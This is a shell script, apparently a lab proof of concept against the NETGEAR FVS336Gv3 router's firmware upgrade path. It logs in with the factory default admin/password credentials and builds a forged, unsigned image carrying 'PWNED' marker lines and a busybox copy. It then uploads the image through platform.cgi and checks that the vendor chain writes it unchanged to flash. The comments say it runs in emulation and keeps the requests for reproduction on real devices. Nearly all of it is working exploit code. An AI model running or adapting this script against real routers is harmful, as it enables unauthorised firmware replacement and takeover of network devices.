#!/bin/sh
# B13-08 / NETGEAR FVS336Gv3 4.3.3-6 - in-guest PoC (run as root through the lab serial channel of the
# emulated device). It does what an administrator's browser does on "Maintenance > Backup > Firmware
# Upgrade", but with a forged image that carries no vendor signature, CRC or valid header:
#   1. log in to the vendor web UI with the factory default admin/password
#   2. POST the forged image to platform.cgi (form imageUpload, button.upgrade.settings_backup)
#   3. show that the vendor chain httpd -> cgi -> settings_backup.htm -> firmware.upgrade() ->
#      firmwareLib.so -> bin/upgrade -> upgradePrep.sh -> upgradeCustom.sh -> flashappimage ->
#      mtd_debug wrote it to the app partition /dev/mtd2 unchanged.
# The HTTPS client is the firmware's own OpenSSL 0.9.8 s_client (a modern host client cannot
# negotiate with this server). Nothing of the vendor update chain is modified; only the flash is
# RAM (tmpfs file -> loop -> block2mtd) and reboot() is a logging stub, see lab_start.sh.
# STATUS IN EMULATION: step 2 (HTTPS login) is accepted by the vendor CGI (syslog: 'Login Successful for
# geardomain user admin(Admin)') but the CGI then segfaults in lib...-umi.so on the flash-less Malta
# board, so no TeamF1Login cookie is returned and the script stops with 'login failed' (see
# emulation_evidence/rerun_upgrade/web_frontend_attempt_run4.txt). The browser-equivalent requests are
# kept here for reproduction on a real device; the executed emulator PoC is poc_firmware_upgrade.sh.
export PATH=/sbin:/bin:/usr/sbin:/usr/bin:/pfrm2.0/bin
export LD_LIBRARY_PATH=/pfrm2.0/lib
H=192.168.0.1
echo "== [1] emulated flash partitions"; cat /proc/mtd
ls -la /tmp/upload/
echo "== [2] web login as admin/password"
BODY='thispage=index.htm&USERDBUsers.UserName=admin&USERDBUsers.Password=password&USERDBDomains.Domainname=geardomain&button.login.USERDBUsers.router_status=Login&Login.userAgent='
printf 'POST /scgi-bin/platform.cgi HTTP/1.1\r\nHost: %s\r\nReferer: https://%s/scgi-bin/platform.cgi\r\nUser-Agent: Mozilla/5.0 (lab)\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: %d\r\nConnection: close\r\n\r\n%s' $H $H ${#BODY} "$BODY" > /tmp/lab-login.req
openssl s_client -connect 127.0.0.1:443 -quiet < /tmp/lab-login.req > /tmp/lab-login.resp 2>/tmp/lab-login.err
echo "s_client rc=$?"; head -5 /tmp/lab-login.resp
echo "-- response markers --"
tr -d '\000' < /tmp/lab-login.resp | grep -i -o -E '<title>[^<]*|TeamF1Login[^;">]{0,60}|cookie[^;">]{0,80}|INVALID[^<"]{0,60}|statusMessage[^<]{0,80}' | sort | uniq -c | head -12
COOKIE=$(sed -n 's/.*TeamF1Login=\([0-9a-zA-Z]*\).*/\1/p' /tmp/lab-login.resp | head -1)
echo "TeamF1Login cookie = [$COOKIE]"
[ -z "$COOKIE" ] && { echo "login failed"; exit 1; }
echo "== [3] forged image: 64-byte header + marker lines + a copy of the vendor busybox"
printf 'NS01LTPA.9.9.9-POC-LAB-UNSIGNED-IMAGE-B13-08-NO-SIGNATURE' > /tmp/lab-evil.img
dd if=/dev/zero bs=1 count=$((64 - $(wc -c < /tmp/lab-evil.img))) >> /tmp/lab-evil.img 2>/dev/null
i=0
while [ $i -lt 24 ]; do
  printf 'PWNED-FVS336Gv3-UNSIGNED-IMAGE-%04d: no signature, no CRC, no version check\n' $i
  i=$((i+1))
done >> /tmp/lab-evil.img
cat /bin/busybox >> /tmp/lab-evil.img
SIZE=$(wc -c < /tmp/lab-evil.img)
echo "forged image: $SIZE bytes"; md5sum /tmp/lab-evil.img
echo "bytes the vendor flashappimage writes (everything after the 64-byte header):"
tail -c +65 /tmp/lab-evil.img | md5sum
echo "== [4] POST the forged image to platform.cgi (multipart form imageUpload)"
B=---------------------------LabB13o8Boundary
{
  printf -- "--%s\r\nContent-Disposition: form-data; name=\"thispage\"\r\n\r\nsettings_backup.htm\r\n" "$B"
  printf -- "--%s\r\nContent-Disposition: form-data; name=\"button.upgrade.settings_backup\"\r\n\r\nUpgrade\r\n" "$B"
  printf -- "--%s\r\nContent-Disposition: form-data; name=\"txtUploadFile\"; filename=\"evil.img\"\r\nContent-Type: application/octet-stream\r\n\r\n" "$B"
  cat /tmp/lab-evil.img
  printf "\r\n--%s--\r\n" "$B"
} > /tmp/lab-upload.body
LEN=$(wc -c < /tmp/lab-upload.body)
{
  printf 'POST /scgi-bin/platform.cgi HTTP/1.1\r\nHost: %s\r\nCookie: TeamF1Login=%s\r\nContent-Type: multipart/form-data; boundary=%s\r\nContent-Length: %d\r\nConnection: close\r\n\r\n' $H "$COOKIE" "$B" "$LEN"
  cat /tmp/lab-upload.body
} > /tmp/lab-upload.req
T0=$(cut -d. -f1 /proc/uptime)
openssl s_client -connect 127.0.0.1:443 -quiet < /tmp/lab-upload.req > /tmp/lab-upload.resp 2>/tmp/lab-upload.err
echo "s_client rc=$? after $(( $(cut -d. -f1 /proc/uptime) - T0 ))s, $(wc -c < /tmp/lab-upload.resp) response bytes"
echo "-- response head --"; head -12 /tmp/lab-upload.resp
echo "-- response body (markers) --"
tr -d '\000' < /tmp/lab-upload.resp | grep -o -i -E 'FIRMWARE_INVALID_FILE|ADMIN_REQD|countDown[^;<]{0,40}|Upgrade[^<]{0,60}|reloading[^"]{0,60}|<title>[^<]*' | sort | uniq -c | head -12
echo "== [5] device state right after the request"
ls -la /tmp/upload/ /mnt/tmpfs/ 2>&1 | grep -v '^total'
echo "-- processes --"; ps | grep -E 'flash|upgrade|ledctrl|httpd|cgi|reboot' | grep -v grep
cat /tmp/lab-reboot.log 2>/dev/null
echo "== [6] app partition /dev/mtd2 after the upgrade request"
echo "-- first bytes of /dev/mtd2 --"
dd if=/dev/mtd2 bs=64 count=6 2>/dev/null | strings | head -8
echo "-- md5 of what flashappimage wrote (size-64 bytes read back from /dev/mtd2) --"
dd if=/dev/mtd2 bs=64 count=$(( (SIZE-64)/64 )) 2>/dev/null | md5sum
echo "-- md5 of the forged image after its 64-byte header --"
tail -c +65 /tmp/lab-evil.img | md5sum
